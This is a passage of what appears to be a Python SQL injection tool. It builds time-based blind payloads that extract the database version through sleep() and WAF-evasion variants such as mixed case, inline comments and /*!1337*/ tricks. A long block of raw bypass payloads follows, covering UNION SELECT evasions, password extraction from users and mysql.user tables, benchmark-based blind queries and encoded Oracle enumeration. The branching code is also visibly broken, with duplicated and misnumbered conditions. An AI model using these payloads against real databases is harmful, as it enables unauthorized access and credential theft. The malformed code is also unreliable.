		mP = mPLst[(WkId/111)-1]
		tP = "\"/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (112 * len(mPLst)):
		mP = mPLst[(WkId/112)-1]
		tP = "')/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (113 * len(mPLst)):
		mP = mPLst[(WkId/113)-1]
		tP = "')/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (114 * len(mPLst)):
		mP = mPLst[(WkId/114)-1]
		tP = "\")/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (115 * len(mPLst)):
		mP = mPLst[(WkId/115)-1]
		tP = "+&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+&&+(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (116 * len(mPLst)):
		mP = mPLst[(WkId/116)-1]
		tP = "'+&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+&&+(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"
	
	elif WkId <= (117 * len(mPLst)):
		mP = mPLst[(WkId/117)-1]
		tP = "\"+&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+&&+(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (118 * len(mPLst)):
		mP = mPLst[(WkId/118)-1]
		tP = "')+&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+&&+(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (119 * len(mPLst)):
		mP = mPLst[(WkId/119)-1]
		tP = "')+&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+&&+(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (120 * len(mPLst)):
		mP = mPLst[(WkId/120)-1]
		tP = "\")+&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "+&&+(substring(@@version," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"

	elif WkId <= (121 * len(mPLst)):
		mP = mPLst[(WkId/121)-1]
		tP = "/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (122 * len(mPLst)):
		mP = mPLst[(WkId/122)-1]
		tP = "'/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"
	
	elif WkId <= (123 * len(mPLst)):
		mP = mPLst[(WkId/123)-1]
		tP = "\"/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (124 * len(mPLst)):
		mP = mPLst[(WkId/124)-1]
		tP = "')/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (125 * len(mPLst)):
		mP = mPLst[(WkId/125)-1]
		tP = "')/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (126 * len(mPLst)):
		mP = mPLst[(WkId/126)-1]
		tP = "\")/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (127 * len(mPLst)):
		mP = mPLst[(WkId/127)-1]
		tP = "&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (128 * len(mPLst)):
		mP = mPLst[(WkId/128)-1]
		tP = "'&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"
	
	elif WkId <= (129 * len(mPLst)):
		mP = mPLst[(WkId/129)-1]
		tP = "\"&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (130 * len(mPLst)):
		mP = mPLst[(WkId/130)-1]
		tP = "')&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (131 * len(mPLst)):
		mP = mPLst[(WkId/131)-1]
		tP = "')&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (132 * len(mPLst)):
		mP = mPLst[(WkId/132)-1]
		tP = "\")&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1) like'"+VerK[kIdx]+"') like 1"

	elif WkId <= (133 * len(mPLst)):
		mP = mPLst[(WkId/133)-1]
		tP = "/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (134 * len(mPLst)):
		mP = mPLst[(WkId/134)-1]
		tP = "'/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"
	
	elif WkId <= (135 * len(mPLst)):
		mP = mPLst[(WkId/135)-1]
		tP = "\"/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (136 * len(mPLst)):
		mP = mPLst[(WkId/136)-1]
		tP = "')/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (137 * len(mPLst)):
		mP = mPLst[(WkId/137)-1]
		tP = "')/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (138 * len(mPLst)):
		mP = mPLst[(WkId/138)-1]
		tP = "\")/**/&&/**/(select/**/sleep(" + str(AvgTm) + "))" 
		oP = "/**/&&/**/(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (139 * len(mPLst)):
		mP = mPLst[(WkId/139)-1]
		tP = "&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (140 * len(mPLst)):
		mP = mPLst[(WkId/140)-1]
		tP = "'&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"
	
	elif WkId <= (141 * len(mPLst)):
		mP = mPLst[(WkId/141)-1]
		tP = "\"&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (142 * len(mPLst)):
		mP = mPLst[(WkId/142)-1]
		tP = "')&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (143 * len(mPLst)):
		mP = mPLst[(WkId/143)-1]
		tP = "')&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (144 * len(mPLst)):
		mP = mPLst[(WkId/144)-1]
		tP = "\")&&+(select+sleep(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (145 * len(mPLst)):
		mP = mPLst[(WkId/145)-1]
		tP = ")&&+(select+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (146 * len(mPLst)):
		mP = mPLst[(WkId/146)-1]
		tP = "')&&+(select+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (147 * len(mPLst)):
		mP = mPLst[(WkId/147)-1]
		tP = "\")&&+(select+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(substring(@@version," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (148 * len(mPLst)):
		mP = mPLst[(WkId/148)-1]
		tP = ")&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (149 * len(mPLst)):
		mP = mPLst[(WkId/149)-1]
		tP = "')&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (150 * len(mPLst)):
		mP = mPLst[(WkId/150)-1]
		tP = "\")&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (151 * len(mPLst)):
		mP = mPLst[(WkId/151)-1]
		tP = ")&&+(/*!1337sElEcT*/+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(/*!1337SuBstRinG*/(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (152 * len(mPLst)):
		mP = mPLst[(WkId/152)-1]
		tP = "')&&+(/*!1337sElEcT*/+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(/*!1337SuBstRinG*/(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (153 * len(mPLst)):
		mP = mPLst[(WkId/153)-1]
		tP = "\")&&+(/*!1337sElEcT*/+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(/*!1337SuBstRinG*/(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (154 * len(mPLst)):
		mP = mPLst[(WkId/154)-1]
		tP = ")&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)LiKe'"+VerK[kIdx]+"')LiKe'1'"

	elif WkId <= (155 * len(mPLst)):
		mP = mPLst[(WkId/155)-1]
		tP = "')&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)LiKe'"+VerK[kIdx]+"')LiKe'1'"

	elif WkId <= (156 * len(mPLst)):
		mP = mPLst[(WkId/156)-1]
		tP = "\")&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)LiKe'"+VerK[kIdx]+"')LiKe'1'"

	elif WkId <= (157 * len(mPLst)):
		mP = mPLst[(WkId/157)-1]
		tP = ")&&+(/*!1337sElEcT*/+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(/*!1337SuBstRinG*/(@@VeRsIon," + str(cPos) + ",1)LiKe'"+VerK[kIdx]+"')LiKe'1'"

	elif WkId <= (158 * len(mPLst)):
		mP = mPLst[(WkId/158)-1]
		tP = "')&&+(/*!1337sElEcT*/+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(/*!1337SuBstRinG*/(@@VeRsIon," + str(cPos) + ",1)LiKe'"+VerK[kIdx]+"')LiKe'1'"

	elif WkId <= (159 * len(mPLst)):
		mP = mPLst[(WkId/159)-1]
		tP = "\")&&+(/*!1337sElEcT*/+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(/*!1337SuBstRinG*/(@@VeRsIon," + str(cPos) + ",1)LiKe'"+VerK[kIdx]+"')LiKe'1'"

	elif WkId <= (160 * len(mPLst)):
		mP = mPLst[(WkId/160)-1]
		tP = "&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (161 * len(mPLst)):
		mP = mPLst[(WkId/161)-1]
		tP = "'&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (162 * len(mPLst)):
		mP = mPLst[(WkId/162)-1]
		tP = "\"&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (163 * len(mPLst)):
		mP = mPLst[(WkId/163)-1]
		tP = "&&+(/*!1337sElEcT*/+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(/*!1337SuBstRinG*/(@@VeRsIon," + str(cPos) + ",1)LiKe'"+VerK[kIdx]+"')LiKe'1'"

	elif WkId <= (164 * len(mPLst)):
		mP = mPLst[(WkId/164)-1]
		tP = "'&&+(/*!1337sElEcT*/+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(/*!1337SuBstRinG*/(@@VeRsIon," + str(cPos) + ",1)LiKe'"+VerK[kIdx]+"')LiKe'1'"

	elif WkId <= (165 * len(mPLst)):
		mP = mPLst[(WkId/165)-1]
		tP = "\"&&+(/*!1337sElEcT*/+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(/*!1337SuBstRinG*/(@@VeRsIon," + str(cPos) + ",1)LiKe'"+VerK[kIdx]+"')LiKe'1'"

	elif WkId <= (166 * len(mPLst)):
		mP = mPLst[(WkId/157)-1]
		tP = ")&&+(/*!1337sElEcT*/+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(/*!1337SuBstRinG*/(@@VeRsIon," + str(cPos) + ",1)LiKe'"+VerK[kIdx]+"')LiKe'1'"

	elif WkId <= (158 * len(mPLst)):
		mP = mPLst[(WkId/158)-1]
		tP = "')&&+(/*!1337sElEcT*/+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(/*!1337SuBstRinG*/(@@VeRsIon," + str(cPos) + ",1)LiKe'"+VerK[kIdx]+"')LiKe'1'"

	elif WkId <= (159 * len(mPLst)):
		mP = mPLst[(WkId/159)-1]
		tP = "\")&&+(/*!1337sElEcT*/+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(/*!1337SuBstRinG*/(@@VeRsIon," + str(cPos) + ",1)LiKe'"+VerK[kIdx]+"')LiKe'1'"

	elif WkId <= (160 * len(mPLst)):
		mP = mPLst[(WkId/160)-1]
		tP = "&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (161 * len(mPLst)):
		mP = mPLst[(WkId/161)-1]
		tP = "'&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (162 * len(mPLst)):
		mP = mPLst[(WkId/162)-1]
		tP = "\"&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (163 * len(mPLst)):
		mP = mPLst[(WkId/163)-1]
		tP = "&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (164 * len(mPLst)):
		mP = mPLst[(WkId/164)-1]
		tP = "'&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	elif WkId <= (165 * len(mPLst)):
		mP = mPLst[(WkId/165)-1]
		tP = "\"&&+(sElEcT+SlEeP(" + str(AvgTm) + "))" 
		oP = "&&+(SuBstRinG(@@VeRsIon," + str(cPos) + ",1)like'"+VerK[kIdx]+"')like'1'"

	return mP, tP, oP







'''
	print "/**//*50000and*//**/(/*50000select*/ " + sleepTxt + ")/**//*50000and*//**/(/*50000substring*/(/*50000version()*/," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	print "/**/a/**/nd/**/(se/**/lect " + sleepTxt + ")/**/a/**/nd/**/(subs/**/tring(ve/**/rsion()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	print "/**/REVERSE(dna)/**/(REVERSE(tceles) " + sleepTxt + ")/**/REVERSE(dna)/**/(REVERSE(gnirtsbus)(version()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	?id=123/*/#\*/union/*/#\*/select/*/#\*/1,2,3/*/#\*/from/*/#\*/admin
id=2/*/*/union/*/*/select/*/*/from/*/*/1,2,3
1' unIoN SeLect 1
1' union%0d%0aselect%0d%0a1
1' union%a0select%a01
1' union/**/select/**/1
1' union/**)*/select/**)*/1
1' union/*--*/select/*--*/1
1'/*!5000union*//*!5000select*/1
1' union all select 1
1' union distinct select 1
1' union distinctrow select 1
1e1union select 1 //select user from mysql.user where user = 'root' and 1=1e1union select 1
xx select xxx, 1e1from xxx //select user,password from mysql.user where user = 'root' and 1=1e1union select user,1e1from mysql.user;
(select "/*") union all select xxx from xxx-- */
1' u%nion se%lect 1 (iis asp)
1' u%u006eion se%u006cect 1 (iis asp)
1' \Nunion select 1
001100100010011100100000011101010110111001101001011011110110111000100000011100110110010101101100011001010110001101110100001000000011000100101100001100100010110000110011001011000111010101110011011001010111001000101000001010010010110000110101001011000011011000100000011001100111001001101111011011010010000000100011
?id=74+u%nion+s%elect 1,2,3,4,5,6 from
select{x table_name}from{x information_schema.tables}
SELECT(UNHEX(UNHEX(333532453335324533323335)));
' - (IF(MID(version(),1,1) LIKE 5, BENCHMARK(100000,SHA1('true')), false)) - '
select * from users where id=8E0union select 1,2,3,4,5,6,7,8,9,0
select * from users where id=8.0union select 1,2,3,4,5,6,7,8,9,0
select * from users where id=\Nunion select 1,2,3,4,5,6,7,8,9,0
where id=.1union/*.1*/select-.1
where id=.1union/*.1*/select!.1
where id=.1union/*.1*/select~.1
where id=.1union/*.1*/select(1)
where id=.1union/*.1*/select`host`from mysql.user
where id=.1union/*.1*/select'1'
where id=.1union/*.1*/select"1"
where id=.1union/*.1*/select@1
' - (IF(MID(version(),1,1) LIKE 5, BENCHMARK(100000,SHA1('true')), false)) - '
select * from user where host ='localhost' && 0=0 limit 0,1;
select * from user where host ='localhost' || 1=1 limit 0,1;
select * from(user);
select * from`user`;
'and(true)like(false)union(select(pass)from(users))#
'union [all|distinct] select pass from users#
SELECT 1 FROM dual WHERE 1=1 AND-+-+-+-+~~((1))
' or --+2=- -!!!'2
' or 1 rlike '1
UNION SELECT * FROM ((SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c)
SELECT * FROM (SELECT * FROM user A JOIN user B USING (Host,User)) C;
' or 'a' = n'a # unicode
' or 'a' = b'1100001 # binary
' or 'a' = x'61 # hexadecimal
' and substr(data,1,1) = 0x61# 0x6162
' and substr(data,1,1) = unhex(61)# unhex(6162)
' and substr(data,1,1) = char(97)# char(97,98)
' and substr(data,1,1) = lower(conv(10,10,36))# 'a'
' and substr(data,1,1) = lower(conv(11,10,36))# 'b'
' and substr(data,1,1) = lower(conv(36,10,36))# 'z'
AND MID(VERSION(),1,1) = '5'
AND SELECT SUBSTR(column_name,1,1) FROM information_schema.columns > 'A'
' and substr(data,1,1) = 'a'#
' and substring(data,1,1) = 'a'#
' and mid(data,1,1) = 'a'#
' and substr(data from 1 for 1) = 'a'#
lpad(data,1,space(1)) // lpad('hi',4,'?') = '??hi'
rpad(data,1,space(1)) // rpad('hi',4,'?') = 'hi??'
left(data,1)
reverse(right(reverse(data),1))
insert(insert(version(),1,0,space(0)),2,222,space(0))
1'and 0x61=(/*foo*/SELECT mid(pass,1,1) from users limit 1,1)and'1
'-if(locate('f',data),1,0)#
length(trim(leading 'a' FROM data)) # length will be shorter
length(replace(data, 'a', '')) # length will be shorter
foo'div count(select`pass`from(users)where mid(pass,1,1)rlike\nlower(conv(10,pi()*pi(),pi()*pi())) )-'0
select * from table where id = 1 AND if((ascii(lower(substring((select user()),$i,1))))!=$s,1,benchmark(2000000,md5(now())))
' - (IF(MID(version(),1,1) LIKE 5, BENCHMARK(100000,SHA1('true')), false)) - '
false !pi() 0 ceil(pi()*pi()) 10 ceil((pi()+pi())*pi()) 20
true !!pi() 1 ceil(pi()*pi())+true 11 ceil(ceil(pi())*version()) 21
true+true 2 ceil(pi()+pi()+version()) 12 ceil(pi()*ceil(pi()+pi())) 22
floor(pi()) 3 floor(pi()*pi()+pi()) 13 ceil((pi()+ceil(pi()))*pi()) 23
ceil(pi()) 4 ceil(pi()*pi()+pi()) 14 ceil(pi())*ceil(version()) 24
floor(version()) 5 ceil(pi()*pi()+version()) 15 floor(pi()*(version()+pi())) 25
ceil(version()) 6 floor(pi()*version()) 16 floor(version()*version()) 26
ceil(pi()+pi()) 7 ceil(pi()*version()) 17 ceil(version()*version()) 27
floor(version()+pi()) 8 ceil(pi()*version())+true 18 ceil(pi()*pi()*pi()-pi()) 28
floor(pi()*pi()) 9 floor((pi()+pi())*pi()) 19 floor(pi()*pi()*floor(pi())) 29
false !pi() 0 ceil(pi()*pi()) 10 A ceil((pi()+pi())*pi()) 20 K
true !!pi() 1 ceil(pi()*pi())+true 11 B ceil(ceil(pi())*version()) 21 L
true+true 2 ceil(pi()+pi()+version()) 12 C ceil(pi()*ceil(pi()+pi())) 22 M
floor(pi()) 3 floor(pi()*pi()+pi()) 13 D ceil((pi()+ceil(pi()))*pi()) 23 N
ceil(pi()) 4 ceil(pi()*pi()+pi()) 14 E ceil(pi())*ceil(version()) 24 O
floor(version()) 5 ceil(pi()*pi()+version()) 15 F floor(pi()*(version()+pi())) 25 P
ceil(version()) 6 floor(pi()*version()) 16 G floor(version()*version()) 26 Q
ceil(pi()+pi()) 7 ceil(pi()*version()) 17 H ceil(version()*version()) 27 R
floor(version()+pi()) 8 ceil(pi()*version())+true 18 I ceil(pi()*pi()*pi()-pi()) 28 S
floor(pi()*pi()) 9 floor((pi()+pi())*pi()) 19 J floor(pi()*pi()*floor(pi())) 29 T
?act=buy&id=1%0AAND 1=user


?query=1%27>(select.``.schema_name from (select.``.schema_name,if(ascii(mid((select * from test.flag),1,1))=102,(benchmark(5000000,sha(1))),1) from information_schema.schemata)x)%23
?query=1' || if(ascii(substr((/*!select*/ */*a!*/from test.flag),1,1))=97,1,0)%23
/?id=123/*\~500001/*/union/*\~500001/*/select/*\~500001/*/1,2,3
?id=1 ^ (select(ascii((substring((select db_name(1)) ,1,1)))))-108
?id=2 | (select(ascii((substring((select db_name(1)) ,1,1)))))-108
?spm=5176.100241.0.0.eViKRY?id=1%20union%23%0Aselect%20user%20from%20ddd
?id=1'0x00and0x00select0x00*0x00from0x00
1' union distinctrow select/*!USER*/(),/*!DATABASE*/()#
' union distinctrow select unhex('352E352E34322D6C6F67'),unhex('726F6F74406C6F63616C686F7374')#
1' union distinctrow select/*!USER*/(),/*!DATABASE*/()/*f*//*r*//*o*//*m*/users#
id=union /*!50001select*/ * from ddd
1' /*!UNION/**//**/ALL*//*!SELECT*//*!USER*/(),/*!USER*/()#
inject_string=--%00%27+union%20select%20GROUP_CONCAT(DISTINCT%20table_name)%20from%20information_schema.tables%20where%20table_schema=0x73716C6F6C%23+&sanitize_quotes=none&blacklist_level=none&blacklist_keywords=&query_results=all_rows&error_level=verbose&location=where_string&submit=%D7%A2%C9%E4%21
inject_string=--%00%27+union%20select%20GROUP_CONCAT(DISTINCT%20table_name)%20from%20information_schema.tables%20where%20table_schema=0x73716C6F6C%23+&sanitize_quotes=none&blacklist_level=none&blacklist_keywords=&query_results=all_rows&error_level=verbose&location=where_string&submit=%D7%A2%C9%E4%21
id=%20--%20%27%20union%20select%201,2%20from%20users%23
id=' -- ') union select user,database() from users %23&Submit=Submit#
id=/*' union select 1,2 from users%23*/
id='select xx /*from*/``%23
id=/*%27%20union%20select%201,2,3,4%20from%20admin%23*/
id=1/*/\*/and/*/\*/ascii%28substring%28user%28%29,1,1%29%29=114
id=1/*/\*/and/*/\*/ascii%28substring%28user%28%29,2,1%29%29=111 http://localhost/sql.php?id=1/*/\*/and/*/\*/ascii%28substring%28user%28%29,3,1%29%29=111 http://localhost/sql.php?id=1/*/\*/and/*/\*/ascii%28substring%28user%28%29,4,1%29%29=116
99999=(select 1 as '/*') union all select 1 as '*//*',2,3,4,5 from mysql.user as `x*/`%23
.and 1=(select "/*") union all select 1,@@version,3,4,5 from mysql.user-- */
union all /*!/*!select*/1 as %27*/%27,2,3,4,5 from mysql.user%23
xxx'and'0'=(select 1 as [/*]) union all select 1,2,3,4,5,6 from [test] as [*/]--
.and 0=(select 1 as [/*]) union all select 1,2,3,4,5,6 from [test] as [*/]--
.and 0=(select top 1 1 as [/*] from admin as [*//*]) union all select 1 as [*//*],2,username,password,5 from admin as [*/]
xxx'and'0'=(select top 1 '1' as [/*] from admin as [*//*]) union all select 1 as [*//*],2,username,password,5 from admin as [*/]
.and 1=(select 1 as "/*" from dual) union all select 1,2,3,4,5 from dual-- */
xxx'and'a'=(select '/*' from dual) union all select 1,2,3 from dual where '*/'='*/'
99999=(select 1 as '--+') union all select 1,2,3,4,5 from mysql.user%23
99999=(select '--+') union all select 1,2,3,4,5 from mysql.user%23
%2b'--+' union all select 1,'haha',3,4,5 from mysql.user%23
/*--+/*x/*/union all select 1,@@version,@@datadir,4,5 from mysql.user%23
99999=(select{`--+`1}) union all select 1,2,3,4,5 from mysql.user%23
99999=(/*!select--*/1) union all select 1,2,3,4,5 from mysql.user%23
9999.and '1'=(select '-- ') union all select 1,2,3
xxx'and'1'=(select '-- ') union all select 1,2,3
xxx'%2b'--+'union all select 1,2,3
.and '0'=(select top 1 '--+' from admin) union all select 1,2,3 from admin
.and'a'%2b'--+'union all select 1,2,3 from admin
.and 0=(select 1 as "--+") union all select 1,2,3 from dual--
and'a'=(select '--+' from dual) union all select 1,2,3,4,5 from dual--
Q=1' UNION ALL SELECT NULL,NULL,NULL,NULL,CHR(113)||CHR(107)||CHR(112)||CHR(106)||CHR(113)||NVL(CAST(OWNER AS VARCHAR(4000)),CHR(32))||CHR(113)||CHR(112)||CHR(118)||CHR(112)||CHR(113) FROM (SELECT DISTINCT(OWNER) FROM SYS.ALL_TABLES)--
Q=%u0031%u0027%u0020%u0055%u004E%u0049%u004F%u004E%u0020%u0041%u004C%u004C%u0020%u0053%u0045%u004C%u0045%u0043%u0054%u0020%u004E%u0055%u004C%u004C%u002C%u004E%u0055%u004C%u004C%u002C%u004E%u0055%u004C%u004C%u002C%u004E%u0055%u004C%u004C%u002C%u0043%u0048%u0052%u0028%u0031%u0031%u0033%u0029%u007C%u007C%u0043%u0048%u0052%u0028%u0031%u0030%u0037%u0029%u007C%u007C%u0043%u0048%u0052%u0028%u0031%u0031%u0032%u0029%u007C%u007C%u0043%u0048%u0052%u0028%u0031%u0030%u0036%u0029%u007C%u007C%u0043%u0048%u0052%u0028%u0031%u0031%u0033%u0029%u007C%u007C%u004E%u0056%u004C%u0028%u0043%u0041%u0053%u0054%u0028%u004F%u0057%u004E%u0045%u0052%u0020%u0041%u0053%u0020%u0056%u0041%u0052%u0043%u0048%u0041%u0052%u0028%u0034%u0030%u0030%u0030%u0029%u0029%u002C%u0043%u0048%u0052%u0028%u0033%u0032%u0029%u0029%u007C%u007C%u0043%u0048%u0052%u0028%u0031%u0031%u0033%u0029%u007C%u007C%u0043%u0048%u0052%u0028%u0031%u0031%u0032%u0029%u007C%u007C%u0043%u0048%u0052%u0028%u0031%u0031%u0038%u0029%u007C%u007C%u0043%u0048%u0052%u0028%u0031%u0031%u0032%u0029%u007C%u007C%u0043%u0048%u0052%u0028%u0031%u0031%u0033%u0029%u0020%u0046%u0052%u004F%u004D%u0020%u0028%u0053%u0045%u004C%u0045%u0043%u0054%u0020%u0044%u0049%u0053%u0054%u0049%u004E%u0043%u0054%u0028%u004F%u0057%u004E%u0045%u0052%u0029%u0020%u0046%u0052%u004F%u004D%u0020%u0053%u0059%u0053%u002E%u0041%u004C%u004C%u005F%u0054%u0041%u0042%u004C%u0045%u0053%u0029%u002D%u002D%u0020
